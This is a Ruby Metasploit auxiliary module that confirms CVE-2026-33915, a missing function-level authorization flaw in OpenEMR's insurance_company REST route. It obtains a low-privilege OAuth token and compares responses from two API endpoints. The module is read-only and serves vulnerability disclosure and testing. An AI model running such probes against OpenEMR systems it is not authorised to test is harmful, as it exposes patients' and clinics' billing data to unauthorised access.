##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 insurance_company REST Route Missing Authorization',
        'Description' => %q{
          Missing function-level authorization (CWE-862) in the OpenEMR REST API prior to 8.0.0.3.
          The /api/insurance_company routes invoke the controller without calling
          RestConfig::request_authorization_check(), unlike the patient/encounter routes (the fix
          adds the acct/bill ACL check). Any authenticated OAuth token - including a low-priv
          account with no billing ACL - reaches the insurance_company controller. This module
          confirms the flaw read-only and differentially: with a low-priv bearer, the insurance
          route reaches the controller (not a 401/403 authz denial) while the ACL-checked
          /api/user route returns 401/403 for the same token.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33915']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('APIBASE', [true, 'REST API base path', '/apis/default']),
        OptString.new('USERNAME', [true, 'OpenEMR username (low-priv, no billing ACL)', 'lowpriv']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('OAUTHHOST', [true, 'Host used for the OAuth flow (must match site_addr_oath)', 'localhost']),
        OptString.new('PYTHON', [true, 'Python interpreter with playwright', '/home/rezwan/openemr-lab/.amender-bvenv/bin/python']),
        OptString.new('HELPER', [true, 'Path to oauth_login.py bearer helper', '/home/rezwan/openemr-lab/src/oauth_login.py']),
        OptString.new('BEARER', [false, 'Optional pre-minted OAuth token (skips the helper)', ''])
      ]
    )
  end

  SCOPE = 'openid offline_access api:oemr user/insurance_company.read user/patient.read user/user.read'.freeze

  def mint_bearer(scope)
    return datastore['BEARER'] unless datastore['BEARER'].to_s.empty?

    require 'open3'
    target = "http://#{datastore['OAUTHHOST']}:#{datastore['RPORT']}"
    cmd = [datastore['PYTHON'], datastore['HELPER'], '--target', target,
           '--user', datastore['USERNAME'], '--password', datastore['PASSWORD'],
           '--scope', scope, '--emit-token']
    print_status("Minting OAuth bearer as '#{datastore['USERNAME']}' via oauth_login.py...")
    begin
      token, err, status = ::Open3.capture3(*cmd)
    rescue StandardError => e
      print_error("Could not run OAuth helper: #{e.message}")
      return nil
    end
    unless status.success?
      print_error("OAuth helper failed (exit #{status.exitstatus}): #{err.to_s.strip[0, 300]}")
      return nil
    end
    token = token.to_s.strip
    if token.empty?
      print_error('OAuth helper returned an empty token')
      return nil
    end
    print_good("Bearer minted (#{token.length} chars)")
    token
  end

  def api_get(path)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], datastore['APIBASE'], path),
      'headers' => { 'Authorization' => "Bearer #{@bearer}" }
    )
  end

  def run
    @bearer = mint_bearer(SCOPE)
    return if @bearer.nil?

    ins = api_get('api/insurance_company')
    usr = api_get('api/user')
    if ins.nil? || usr.nil?
      print_error('No response from REST API')
      return
    end

    ins_reached = ![401, 403].include?(ins.code)
    usr_denied = [401, 403].include?(usr.code)

    print_status("GET /api/insurance_company -> #{ins.code} (reached_controller=#{ins_reached})")
    print_status("GET /api/user             -> #{usr.code} (acl_denied=#{usr_denied})")

    if ins_reached && usr_denied
      print_good('CVE-2026-33915 confirmed - insurance_company route processed a non-authorized ' \
                 'token (no request_authorization_check) while the ACL-checked /api/user denied ' \
                 'the same token. Missing function-level authorization (CWE-862).')
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'insurance_company REST route missing authorization (differential)')
    else
      print_error('Not confirmed (insurance route also denied, or /api/user not ACL-gated for this token)')
    end
  end
end
